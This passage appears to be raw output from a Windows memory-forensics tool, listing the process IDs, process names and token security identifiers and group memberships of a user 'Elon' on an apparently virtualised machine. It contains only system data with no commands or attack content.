3616    userinit.exe    S-1-5-32-544    Administrators
3616    userinit.exe    S-1-5-32-545    Users
3616    userinit.exe    S-1-5-4 Interactive
3616    userinit.exe    S-1-2-1 Console Logon (Users who are logged onto the physical console)
3616    userinit.exe    S-1-5-11        Authenticated Users
3616    userinit.exe    S-1-5-15        This Organization
3616    userinit.exe    S-1-5-113       Local Account
3616    userinit.exe    S-1-5-5-0-277248        Logon Session
3616    userinit.exe    S-1-2-0 Local (Users with the ability to log in locally)
3616    userinit.exe    S-1-5-64-10     NTLM Authentication
3616    userinit.exe    S-1-16-8192     Medium Mandatory Level
3656    explorer.exe    S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
3656    explorer.exe    S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
3656    explorer.exe    S-1-1-0 Everyone
3656    explorer.exe    S-1-5-114       Local Account (Member of Administrators)
3656    explorer.exe    S-1-5-32-544    Administrators
3656    explorer.exe    S-1-5-32-545    Users
3656    explorer.exe    S-1-5-4 Interactive
3656    explorer.exe    S-1-2-1 Console Logon (Users who are logged onto the physical console)
3656    explorer.exe    S-1-5-11        Authenticated Users
3656    explorer.exe    S-1-5-15        This Organization
3656    explorer.exe    S-1-5-113       Local Account
3656    explorer.exe    S-1-5-5-0-277248        Logon Session
3656    explorer.exe    S-1-2-0 Local (Users with the ability to log in locally)
3656    explorer.exe    S-1-5-64-10     NTLM Authentication
3656    explorer.exe    S-1-16-8192     Medium Mandatory Level
3148    svchost.exe     S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
3148    svchost.exe     S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
3148    svchost.exe     S-1-1-0 Everyone
3148    svchost.exe     S-1-5-114       Local Account (Member of Administrators)
3148    svchost.exe     S-1-5-32-544    Administrators
3148    svchost.exe     S-1-5-32-545    Users
3148    svchost.exe     S-1-5-4 Interactive
3148    svchost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
3148    svchost.exe     S-1-5-11        Authenticated Users
3148    svchost.exe     S-1-5-15        This Organization
3148    svchost.exe     S-1-5-113       Local Account
3148    svchost.exe     S-1-5-5-0-277248        Logon Session
3148    svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
3148    svchost.exe     S-1-5-64-10     NTLM Authentication
3148    svchost.exe     S-1-16-8192     Medium Mandatory Level
4356    StartMenuExper  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
4356    StartMenuExper  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
4356    StartMenuExper  S-1-1-0 Everyone
4356    StartMenuExper  S-1-5-114       Local Account (Member of Administrators)
4356    StartMenuExper  S-1-5-32-544    Administrators
4356    StartMenuExper  S-1-5-32-545    Users
4356    StartMenuExper  S-1-5-4 Interactive
4356    StartMenuExper  S-1-2-1 Console Logon (Users who are logged onto the physical console)
4356    StartMenuExper  S-1-5-11        Authenticated Users
4356    StartMenuExper  S-1-5-15        This Organization
4356    StartMenuExper  S-1-5-113       Local Account
4356    StartMenuExper  S-1-5-5-0-277248        Logon Session
4356    StartMenuExper  S-1-2-0 Local (Users with the ability to log in locally)
4356    StartMenuExper  S-1-5-64-10     NTLM Authentication
4356    StartMenuExper  S-1-16-4096     Low Mandatory Level
4500    RuntimeBroker.  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
4500    RuntimeBroker.  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
4500    RuntimeBroker.  S-1-1-0 Everyone
4500    RuntimeBroker.  S-1-5-114       Local Account (Member of Administrators)
4500    RuntimeBroker.  S-1-5-32-544    Administrators
4500    RuntimeBroker.  S-1-5-32-545    Users
4500    RuntimeBroker.  S-1-5-4 Interactive
4500    RuntimeBroker.  S-1-2-1 Console Logon (Users who are logged onto the physical console)
4500    RuntimeBroker.  S-1-5-11        Authenticated Users
4500    RuntimeBroker.  S-1-5-15        This Organization
4500    RuntimeBroker.  S-1-5-113       Local Account
4500    RuntimeBroker.  S-1-5-5-0-277248        Logon Session
4500    RuntimeBroker.  S-1-2-0 Local (Users with the ability to log in locally)
4500    RuntimeBroker.  S-1-5-64-10     NTLM Authentication
4500    RuntimeBroker.  S-1-16-8192     Medium Mandatory Level
4696    SearchApp.exe   S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
4696    SearchApp.exe   S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
4696    SearchApp.exe   S-1-1-0 Everyone
4696    SearchApp.exe   S-1-5-114       Local Account (Member of Administrators)
4696    SearchApp.exe   S-1-5-32-544    Administrators
4696    SearchApp.exe   S-1-5-32-545    Users
4696    SearchApp.exe   S-1-5-4 Interactive
4696    SearchApp.exe   S-1-2-1 Console Logon (Users who are logged onto the physical console)
4696    SearchApp.exe   S-1-5-11        Authenticated Users
4696    SearchApp.exe   S-1-5-15        This Organization
4696    SearchApp.exe   S-1-5-113       Local Account
4696    SearchApp.exe   S-1-5-5-0-277248        Logon Session
4696    SearchApp.exe   S-1-2-0 Local (Users with the ability to log in locally)
4696    SearchApp.exe   S-1-5-64-10     NTLM Authentication
4696    SearchApp.exe   S-1-16-4096     Low Mandatory Level
4796    RuntimeBroker.  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
4796    RuntimeBroker.  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
4796    RuntimeBroker.  S-1-1-0 Everyone
4796    RuntimeBroker.  S-1-5-114       Local Account (Member of Administrators)
4796    RuntimeBroker.  S-1-5-32-544    Administrators
4796    RuntimeBroker.  S-1-5-32-545    Users
4796    RuntimeBroker.  S-1-5-4 Interactive
4796    RuntimeBroker.  S-1-2-1 Console Logon (Users who are logged onto the physical console)
4796    RuntimeBroker.  S-1-5-11        Authenticated Users
4796    RuntimeBroker.  S-1-5-15        This Organization
4796    RuntimeBroker.  S-1-5-113       Local Account
4796    RuntimeBroker.  S-1-5-5-0-277248        Logon Session
4796    RuntimeBroker.  S-1-2-0 Local (Users with the ability to log in locally)
4796    RuntimeBroker.  S-1-5-64-10     NTLM Authentication
4796    RuntimeBroker.  S-1-16-8192     Medium Mandatory Level
5180    RuntimeBroker.  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
5180    RuntimeBroker.  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
5180    RuntimeBroker.  S-1-1-0 Everyone
5180    RuntimeBroker.  S-1-5-114       Local Account (Member of Administrators)
5180    RuntimeBroker.  S-1-5-32-544    Administrators
5180    RuntimeBroker.  S-1-5-32-545    Users
5180    RuntimeBroker.  S-1-5-4 Interactive
5180    RuntimeBroker.  S-1-2-1 Console Logon (Users who are logged onto the physical console)
5180    RuntimeBroker.  S-1-5-11        Authenticated Users
5180    RuntimeBroker.  S-1-5-15        This Organization
5180    RuntimeBroker.  S-1-5-113       Local Account
5180    RuntimeBroker.  S-1-5-5-0-277248        Logon Session
5180    RuntimeBroker.  S-1-2-0 Local (Users with the ability to log in locally)
5180    RuntimeBroker.  S-1-5-64-10     NTLM Authentication
5180    RuntimeBroker.  S-1-16-8192     Medium Mandatory Level
5488    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
5488    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
5488    msedge.exe      S-1-1-0 Everyone
5488    msedge.exe      S-1-5-114       Local Account (Member of Administrators)
5488    msedge.exe      S-1-5-32-544    Administrators
5488    msedge.exe      S-1-5-32-545    Users
5488    msedge.exe      S-1-5-4 Interactive
5488    msedge.exe      S-1-2-1 Console Logon (Users who are logged onto the physical console)
5488    msedge.exe      S-1-5-11        Authenticated Users
5488    msedge.exe      S-1-5-15        This Organization
5488    msedge.exe      S-1-5-113       Local Account
5488    msedge.exe      S-1-5-5-0-277248        Logon Session
5488    msedge.exe      S-1-2-0 Local (Users with the ability to log in locally)
5488    msedge.exe      S-1-5-64-10     NTLM Authentication
5488    msedge.exe      S-1-16-8192     Medium Mandatory Level
5540    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
5540    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
5540    msedge.exe      S-1-1-0 Everyone
5540    msedge.exe      S-1-5-114       Local Account (Member of Administrators)
5540    msedge.exe      S-1-5-32-544    Administrators
5540    msedge.exe      S-1-5-32-545    Users
5540    msedge.exe      S-1-5-4 Interactive
5540    msedge.exe      S-1-2-1 Console Logon (Users who are logged onto the physical console)
5540    msedge.exe      S-1-5-11        Authenticated Users
5540    msedge.exe      S-1-5-15        This Organization
5540    msedge.exe      S-1-5-113       Local Account
5540    msedge.exe      S-1-5-5-0-277248        Logon Session
5540    msedge.exe      S-1-2-0 Local (Users with the ability to log in locally)
5540    msedge.exe      S-1-5-64-10     NTLM Authentication
5540    msedge.exe      S-1-16-8192     Medium Mandatory Level
5760    svchost.exe     S-1-5-19        NT Authority
5760    svchost.exe     S-1-16-16384    System Mandatory Level
5760    svchost.exe     S-1-1-0 Everyone
5760    svchost.exe     S-1-5-32-545    Users
5760    svchost.exe     S-1-5-6 Service
5760    svchost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
5760    svchost.exe     S-1-5-11        Authenticated Users
5760    svchost.exe     S-1-5-15        This Organization
5760    svchost.exe     S-1-5-80-3215268152-2863950836-530904203-4246843131-2183915461  FDResPub
5760    svchost.exe     S-1-5-80-1659118645-3148100556-861291880-3953320898-4045657812  QWAVE
5760    svchost.exe     S-1-5-80-3168472476-176724102-2968832672-2340942973-2241613192  SensrSvc
5760    svchost.exe     S-1-5-80-486568272-975562994-1883531608-2732234258-332540751    SSDPSRV
5760    svchost.exe     S-1-5-80-448846144-1414373772-1578130625-718576682-2306699751   upnphost
5760    svchost.exe     S-1-5-80-1555863574-1012459212-3842453055-37978308-1142448422   wcncsvc
5760    svchost.exe     S-1-5-5-0-658340        Logon Session
5760    svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
5760    svchost.exe     S-1-5-32-1488445330-856673777-1515413738-1380768593-2977925950-2228326386-886087428-2802422674  -
5760    svchost.exe     S-1-5-32-383293015-3350740429-1839969850-1819881064-1569454686-4198502490-78857879-1413643331   -
5760    svchost.exe     S-1-5-32-2035927579-283314533-3422103930-3587774809-765962649-3034203285-3544878962-607181067   -
5760    svchost.exe     S-1-5-32-3659434007-2290108278-1125199667-3679670526-1293081662-2164323352-1777701501-2595986263        -
5760    svchost.exe     S-1-5-32-11742800-2107441976-3443185924-4134956905-3840447964-3749968454-3843513199-670971053   -
5760    svchost.exe     S-1-5-32-3523901360-1745872541-794127107-675934034-1867954868-1951917511-1111796624-2052600462  -
5768    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
5768    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
5768    msedge.exe      S-1-1-0 Everyone
5768    msedge.exe      S-1-5-114       Local Account (Member of Administrators)
5768    msedge.exe      S-1-5-32-544    Administrators
5768    msedge.exe      S-1-5-32-545    Users
5768    msedge.exe      S-1-5-4 Interactive
5768    msedge.exe      S-1-2-1 Console Logon (Users who are logged onto the physical console)
5768    msedge.exe      S-1-5-11        Authenticated Users
5768    msedge.exe      S-1-5-15        This Organization
5768    msedge.exe      S-1-5-113       Local Account
5768    msedge.exe      S-1-5-5-0-277248        Logon Session
5768    msedge.exe      S-1-2-0 Local (Users with the ability to log in locally)
5768    msedge.exe      S-1-5-64-10     NTLM Authentication
5768    msedge.exe      S-1-16-4096     Low Mandatory Level
5780    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
5780    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
5780    msedge.exe      S-1-1-0 Everyone
5780    msedge.exe      S-1-5-114       Local Account (Member of Administrators)
5780    msedge.exe      S-1-5-32-544    Administrators
5780    msedge.exe      S-1-5-32-545    Users
5780    msedge.exe      S-1-5-4 Interactive
5780    msedge.exe      S-1-2-1 Console Logon (Users who are logged onto the physical console)
5780    msedge.exe      S-1-5-11        Authenticated Users
5780    msedge.exe      S-1-5-15        This Organization
5780    msedge.exe      S-1-5-113       Local Account
5780    msedge.exe      S-1-5-5-0-277248        Logon Session
5780    msedge.exe      S-1-2-0 Local (Users with the ability to log in locally)
5780    msedge.exe      S-1-5-64-10     NTLM Authentication
5780    msedge.exe      S-1-16-8192     Medium Mandatory Level
5792    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
5792    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
5792    msedge.exe      S-1-1-0 Everyone
5792    msedge.exe      S-1-5-114       Local Account (Member of Administrators)
5792    msedge.exe      S-1-5-32-544    Administrators
5792    msedge.exe      S-1-5-32-545    Users
5792    msedge.exe      S-1-5-4 Interactive
5792    msedge.exe      S-1-2-1 Console Logon (Users who are logged onto the physical console)
5792    msedge.exe      S-1-5-11        Authenticated Users
5792    msedge.exe      S-1-5-15        This Organization
5792    msedge.exe      S-1-5-113       Local Account
5792    msedge.exe      S-1-5-5-0-277248        Logon Session
5792    msedge.exe      S-1-2-0 Local (Users with the ability to log in locally)
5792    msedge.exe      S-1-5-64-10     NTLM Authentication
5792    msedge.exe      S-1-16-0        Untrusted Mandatory Level
5848    SecurityHealth  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
5848    SecurityHealth  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
5848    SecurityHealth  S-1-1-0 Everyone
5848    SecurityHealth  S-1-5-114       Local Account (Member of Administrators)
5848    SecurityHealth  S-1-5-32-544    Administrators
5848    SecurityHealth  S-1-5-32-545    Users
5848    SecurityHealth  S-1-5-4 Interactive
5848    SecurityHealth  S-1-2-1 Console Logon (Users who are logged onto the physical console)
5848    SecurityHealth  S-1-5-11        Authenticated Users
5848    SecurityHealth  S-1-5-15        This Organization
5848    SecurityHealth  S-1-5-113       Local Account
5848    SecurityHealth  S-1-5-5-0-277248        Logon Session
5848    SecurityHealth  S-1-2-0 Local (Users with the ability to log in locally)
5848    SecurityHealth  S-1-5-64-10     NTLM Authentication
5848    SecurityHealth  S-1-16-8192     Medium Mandatory Level
6268    SecurityHealth  S-1-5-18        Local System
6268    SecurityHealth  S-1-16-16384    System Mandatory Level
6268    SecurityHealth  S-1-1-0 Everyone
6268    SecurityHealth  S-1-5-32-545    Users
6268    SecurityHealth  S-1-5-6 Service
6268    SecurityHealth  S-1-2-1 Console Logon (Users who are logged onto the physical console)
6268    SecurityHealth  S-1-5-11        Authenticated Users
6268    SecurityHealth  S-1-5-15        This Organization
6268    SecurityHealth  S-1-5-80-259296475-4084429506-1152984619-38739575-565535606     -
6268    SecurityHealth  S-1-5-5-0-678868        Logon Session
6268    SecurityHealth  S-1-2-0 Local (Users with the ability to log in locally)
6268    SecurityHealth  S-1-5-32-544    Administrators
6368    vmtoolsd.exe    S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
6368    vmtoolsd.exe    S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
6368    vmtoolsd.exe    S-1-1-0 Everyone
6368    vmtoolsd.exe    S-1-5-114       Local Account (Member of Administrators)
6368    vmtoolsd.exe    S-1-5-32-544    Administrators
6368    vmtoolsd.exe    S-1-5-32-545    Users
6368    vmtoolsd.exe    S-1-5-4 Interactive
6368    vmtoolsd.exe    S-1-2-1 Console Logon (Users who are logged onto the physical console)
6368    vmtoolsd.exe    S-1-5-11        Authenticated Users
6368    vmtoolsd.exe    S-1-5-15        This Organization
6368    vmtoolsd.exe    S-1-5-113       Local Account
6368    vmtoolsd.exe    S-1-5-5-0-277248        Logon Session
6368    vmtoolsd.exe    S-1-2-0 Local (Users with the ability to log in locally)
6368    vmtoolsd.exe    S-1-5-64-10     NTLM Authentication
6368    vmtoolsd.exe    S-1-16-8192     Medium Mandatory Level
6604    TextInputHost.  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
6604    TextInputHost.  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
6604    TextInputHost.  S-1-1-0 Everyone
6604    TextInputHost.  S-1-5-114       Local Account (Member of Administrators)
6604    TextInputHost.  S-1-5-32-544    Administrators
6604    TextInputHost.  S-1-5-32-545    Users
6604    TextInputHost.  S-1-5-4 Interactive
6604    TextInputHost.  S-1-2-1 Console Logon (Users who are logged onto the physical console)
6604    TextInputHost.  S-1-5-11        Authenticated Users
6604    TextInputHost.  S-1-5-15        This Organization
6604    TextInputHost.  S-1-5-113       Local Account
6604    TextInputHost.  S-1-5-5-0-277248        Logon Session
6604    TextInputHost.  S-1-2-0 Local (Users with the ability to log in locally)
6604    TextInputHost.  S-1-5-64-10     NTLM Authentication
6604    TextInputHost.  S-1-16-4096     Low Mandatory Level
7540    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
7540    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
7540    msedge.exe      S-1-1-0 Everyone
7540    msedge.exe      S-1-5-114       Local Account (Member of Administrators)
7540    msedge.exe      S-1-5-32-544    Administrators
7540    msedge.exe      S-1-5-32-545    Users
7540    msedge.exe      S-1-5-4 Interactive
7540    msedge.exe      S-1-2-1 Console Logon (Users who are logged onto the physical console)
7540    msedge.exe      S-1-5-11        Authenticated Users
7540    msedge.exe      S-1-5-15        This Organization
7540    msedge.exe      S-1-5-113       Local Account
7540    msedge.exe      S-1-5-5-0-277248        Logon Session
7540    msedge.exe      S-1-2-0 Local (Users with the ability to log in locally)
7540    msedge.exe      S-1-5-64-10     NTLM Authentication
7540    msedge.exe      S-1-16-0        Untrusted Mandatory Level
7176    SkypeApp.exe    S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
7176    SkypeApp.exe    S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
7176    SkypeApp.exe    S-1-1-0 Everyone
7176    SkypeApp.exe    S-1-5-114       Local Account (Member of Administrators)
7176    SkypeApp.exe    S-1-5-32-544    Administrators
7176    SkypeApp.exe    S-1-5-32-545    Users
7176    SkypeApp.exe    S-1-5-4 Interactive
7176    SkypeApp.exe    S-1-2-1 Console Logon (Users who are logged onto the physical console)
7176    SkypeApp.exe    S-1-5-11        Authenticated Users
7176    SkypeApp.exe    S-1-5-15        This Organization
7176    SkypeApp.exe    S-1-5-113       Local Account
7176    SkypeApp.exe    S-1-5-5-0-277248        Logon Session
7176    SkypeApp.exe    S-1-2-0 Local (Users with the ability to log in locally)
7176    SkypeApp.exe    S-1-5-64-10     NTLM Authentication
7176    SkypeApp.exe    S-1-16-4096     Low Mandatory Level
5088    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
5088    msedge.exe      S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
5088    msedge.exe      S-1-1-0 Everyone
5088    msedge.exe      S-1-5-114       Local Account (Member of Administrators)
5088    msedge.exe      S-1-5-32-544    Administrators
5088    msedge.exe      S-1-5-32-545    Users
5088    msedge.exe      S-1-5-4 Interactive
5088    msedge.exe      S-1-2-1 Console Logon (Users who are logged onto the physical console)
5088    msedge.exe      S-1-5-11        Authenticated Users
5088    msedge.exe      S-1-5-15        This Organization
5088    msedge.exe      S-1-5-113       Local Account
5088    msedge.exe      S-1-5-5-0-277248        Logon Session
5088    msedge.exe      S-1-2-0 Local (Users with the ability to log in locally)
5088    msedge.exe      S-1-5-64-10     NTLM Authentication
5088    msedge.exe      S-1-16-4096     Low Mandatory Level
7848    RuntimeBroker.  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
7848    RuntimeBroker.  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
7848    RuntimeBroker.  S-1-1-0 Everyone
7848    RuntimeBroker.  S-1-5-114       Local Account (Member of Administrators)
7848    RuntimeBroker.  S-1-5-32-544    Administrators
7848    RuntimeBroker.  S-1-5-32-545    Users
7848    RuntimeBroker.  S-1-5-4 Interactive
7848    RuntimeBroker.  S-1-2-1 Console Logon (Users who are logged onto the physical console)
7848    RuntimeBroker.  S-1-5-11        Authenticated Users
7848    RuntimeBroker.  S-1-5-15        This Organization
7848    RuntimeBroker.  S-1-5-113       Local Account
7848    RuntimeBroker.  S-1-5-5-0-277248        Logon Session
7848    RuntimeBroker.  S-1-2-0 Local (Users with the ability to log in locally)
7848    RuntimeBroker.  S-1-5-64-10     NTLM Authentication
7848    RuntimeBroker.  S-1-16-8192     Medium Mandatory Level
7792    svchost.exe     S-1-5-19        NT Authority
7792    svchost.exe     S-1-16-16384    System Mandatory Level
7792    svchost.exe     S-1-1-0 Everyone
7792    svchost.exe     S-1-5-32-545    Users
7792    svchost.exe     S-1-5-6 Service
7792    svchost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
7792    svchost.exe     S-1-5-11        Authenticated Users
7792    svchost.exe     S-1-5-15        This Organization
7792    svchost.exe     S-1-5-80-2226967063-754826275-1661302337-2802353169-2369347280  -
7792    svchost.exe     S-1-5-5-0-1867334       Logon Session
7792    svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
7792    svchost.exe     S-1-5-32-1488445330-856673777-1515413738-1380768593-2977925950-2228326386-886087428-2802422674  -
7792    svchost.exe     S-1-5-32-383293015-3350740429-1839969850-1819881064-1569454686-4198502490-78857879-1413643331   -
7792    svchost.exe     S-1-5-32-2035927579-283314533-3422103930-3587774809-765962649-3034203285-3544878962-607181067   -
7792    svchost.exe     S-1-5-32-3659434007-2290108278-1125199667-3679670526-1293081662-2164323352-1777701501-2595986263        -
7792    svchost.exe     S-1-5-32-11742800-2107441976-3443185924-4134956905-3840447964-3749968454-3843513199-670971053   -
7792    svchost.exe     S-1-5-32-3523901360-1745872541-794127107-675934034-1867954868-1951917511-1111796624-2052600462  -
7336    RuntimeBroker.  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
7336    RuntimeBroker.  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
7336    RuntimeBroker.  S-1-1-0 Everyone
7336    RuntimeBroker.  S-1-5-114       Local Account (Member of Administrators)
7336    RuntimeBroker.  S-1-5-32-544    Administrators
7336    RuntimeBroker.  S-1-5-32-545    Users
7336    RuntimeBroker.  S-1-5-4 Interactive
7336    RuntimeBroker.  S-1-2-1 Console Logon (Users who are logged onto the physical console)
7336    RuntimeBroker.  S-1-5-11        Authenticated Users
7336    RuntimeBroker.  S-1-5-15        This Organization
7336    RuntimeBroker.  S-1-5-113       Local Account
7336    RuntimeBroker.  S-1-5-5-0-277248        Logon Session
7336    RuntimeBroker.  S-1-2-0 Local (Users with the ability to log in locally)
7336    RuntimeBroker.  S-1-5-64-10     NTLM Authentication
7336    RuntimeBroker.  S-1-16-8192     Medium Mandatory Level
6780    WWAHost.exe     S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
6780    WWAHost.exe     S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
6780    WWAHost.exe     S-1-1-0 Everyone
6780    WWAHost.exe     S-1-5-114       Local Account (Member of Administrators)
6780    WWAHost.exe     S-1-5-32-544    Administrators
6780    WWAHost.exe     S-1-5-32-545    Users
6780    WWAHost.exe     S-1-5-4 Interactive
6780    WWAHost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
6780    WWAHost.exe     S-1-5-11        Authenticated Users
6780    WWAHost.exe     S-1-5-15        This Organization
6780    WWAHost.exe     S-1-5-113       Local Account
6780    WWAHost.exe     S-1-5-5-0-277248        Logon Session
6780    WWAHost.exe     S-1-2-0 Local (Users with the ability to log in locally)
6780    WWAHost.exe     S-1-5-64-10     NTLM Authentication
6780    WWAHost.exe     S-1-16-4096     Low Mandatory Level
6700    ApplicationFra  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
6700    ApplicationFra  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
6700    ApplicationFra  S-1-1-0 Everyone
6700    ApplicationFra  S-1-5-114       Local Account (Member of Administrators)
6700    ApplicationFra  S-1-5-32-544    Administrators
6700    ApplicationFra  S-1-5-32-545    Users
6700    ApplicationFra  S-1-5-4 Interactive
6700    ApplicationFra  S-1-2-1 Console Logon (Users who are logged onto the physical console)
6700    ApplicationFra  S-1-5-11        Authenticated Users
6700    ApplicationFra  S-1-5-15        This Organization
6700    ApplicationFra  S-1-5-113       Local Account
6700    ApplicationFra  S-1-5-5-0-277248        Logon Session
6700    ApplicationFra  S-1-2-0 Local (Users with the ability to log in locally)
6700    ApplicationFra  S-1-5-64-10     NTLM Authentication
6700    ApplicationFra  S-1-16-8192     Medium Mandatory Level
6016    svchost.exe     S-1-5-20        NT Authority
6016    svchost.exe     S-1-16-16384    System Mandatory Level
6016    svchost.exe     S-1-1-0 Everyone
6016    svchost.exe     S-1-5-32-545    Users
6016    svchost.exe     S-1-5-6 Service
6016    svchost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
6016    svchost.exe     S-1-5-11        Authenticated Users
6016    svchost.exe     S-1-5-15        This Organization
6016    svchost.exe     S-1-5-80-3055155277-3816794035-3994065555-2874236192-2193176987 -
6016    svchost.exe     S-1-5-80-4230913304-2206818457-801678004-120036174-1892434133   TapiSrv
6016    svchost.exe     S-1-5-80-4059739203-877974739-1245631912-527174227-2996563517   Wecsvc
6016    svchost.exe     S-1-5-80-569256582-2953403351-2909559716-1301513147-412116970   WinRM
6016    svchost.exe     S-1-5-5-0-2313677       Logon Session
6016    svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
6212    dllhost.exe     S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
6212    dllhost.exe     S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
6212    dllhost.exe     S-1-1-0 Everyone
6212    dllhost.exe     S-1-5-114       Local Account (Member of Administrators)
6212    dllhost.exe     S-1-5-32-544    Administrators
6212    dllhost.exe     S-1-5-32-545    Users
6212    dllhost.exe     S-1-5-4 Interactive
6212    dllhost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
6212    dllhost.exe     S-1-5-11        Authenticated Users
6212    dllhost.exe     S-1-5-15        This Organization
6212    dllhost.exe     S-1-5-113       Local Account
6212    dllhost.exe     S-1-5-5-0-277248        Logon Session
6212    dllhost.exe     S-1-2-0 Local (Users with the ability to log in locally)
6212    dllhost.exe     S-1-5-64-10     NTLM Authentication
6212    dllhost.exe     S-1-16-8192     Medium Mandatory Level
7692    SgrmBroker.exe  S-1-5-18        Local System
7692    SgrmBroker.exe  S-1-16-16384    System Mandatory Level
7692    SgrmBroker.exe  S-1-1-0 Everyone
7692    SgrmBroker.exe  S-1-5-32-545    Users
7692    SgrmBroker.exe  S-1-5-6 Service
7692    SgrmBroker.exe  S-1-2-1 Console Logon (Users who are logged onto the physical console)
7692    SgrmBroker.exe  S-1-5-11        Authenticated Users
7692    SgrmBroker.exe  S-1-5-15        This Organization
7692    SgrmBroker.exe  S-1-5-80-3706850399-3459138796-2835936764-562029542-397710147   -
7692    SgrmBroker.exe  S-1-5-5-0-2324760       Logon Session
7692    SgrmBroker.exe  S-1-2-0 Local (Users with the ability to log in locally)
7692    SgrmBroker.exe  S-1-5-32-544    Administrators
6760    svchost.exe     S-1-5-19        NT Authority
6760    svchost.exe     S-1-16-16384    System Mandatory Level
6760    svchost.exe     S-1-1-0 Everyone
6760    svchost.exe     S-1-5-32-545    Users
6760    svchost.exe     S-1-5-6 Service
6760    svchost.exe     S-1-2-1 Console Logon (Users who are logged onto the physical console)
6760    svchost.exe     S-1-5-11        Authenticated Users
6760    svchost.exe     S-1-5-15        This Organization
6760    svchost.exe     S-1-5-80-3532809085-2652327567-2620918877-1058261733-582902671  -
6760    svchost.exe     S-1-5-80-2078495744-2416903469-4072184685-3943858305-976987417  AppIDSvc
6760    svchost.exe     S-1-5-80-3935728946-315639613-922904133-3250794525-491832002    -
6760    svchost.exe     S-1-5-80-2381253463-2694003897-3435975801-3559003598-683041300  -
6760    svchost.exe     S-1-5-80-2950457502-2299174248-3328245479-1326271200-3113355612 -
6760    svchost.exe     S-1-5-80-3098585136-2538892366-1097114017-2832417424-2016953023 -
6760    svchost.exe     S-1-5-80-1495648203-2503502111-1597754693-3445174711-1316708627 -
6760    svchost.exe     S-1-5-80-3916113136-2435487254-2535488001-4050622930-2364918814 -
6760    svchost.exe     S-1-5-80-3232712927-1625117661-2590453128-1738570065-3637376297 wscsvc
6760    svchost.exe     S-1-5-5-0-2331529       Logon Session
6760    svchost.exe     S-1-2-0 Local (Users with the ability to log in locally)
6760    svchost.exe     S-1-5-32-1488445330-856673777-1515413738-1380768593-2977925950-2228326386-886087428-2802422674  -
6760    svchost.exe     S-1-5-32-383293015-3350740429-1839969850-1819881064-1569454686-4198502490-78857879-1413643331   -
6760    svchost.exe     S-1-5-32-2035927579-283314533-3422103930-3587774809-765962649-3034203285-3544878962-607181067   -
6760    svchost.exe     S-1-5-32-3659434007-2290108278-1125199667-3679670526-1293081662-2164323352-1777701501-2595986263        -
6760    svchost.exe     S-1-5-32-11742800-2107441976-3443185924-4134956905-3840447964-3749968454-3843513199-670971053   -
6760    svchost.exe     S-1-5-32-3523901360-1745872541-794127107-675934034-1867954868-1951917511-1111796624-2052600462  -
4296    ShellExperienc  S-1-5-21-3274565340-3808842250-3617890653-1001  Elon
4296    ShellExperienc  S-1-5-21-3274565340-3808842250-3617890653-513   Domain Users
4296    ShellExperienc  S-1-1-0 Everyone
4296    ShellExperienc  S-1-5-114       Local Account (Member of Administrators)
4296    ShellExperienc  S-1-5-32-544    Administrators
4296    ShellExperienc  S-1-5-32-545    Users
4296    ShellExperienc  S-1-5-4 Interactive
4296    ShellExperienc  S-1-2-1 Console Logon (Users who are logged onto the physical console)
4296    ShellExperienc  S-1-5-11        Authenticated Users
4296    ShellExperienc  S-1-5-15        This Organization
4296    ShellExperienc  S-1-5-113       Local Account
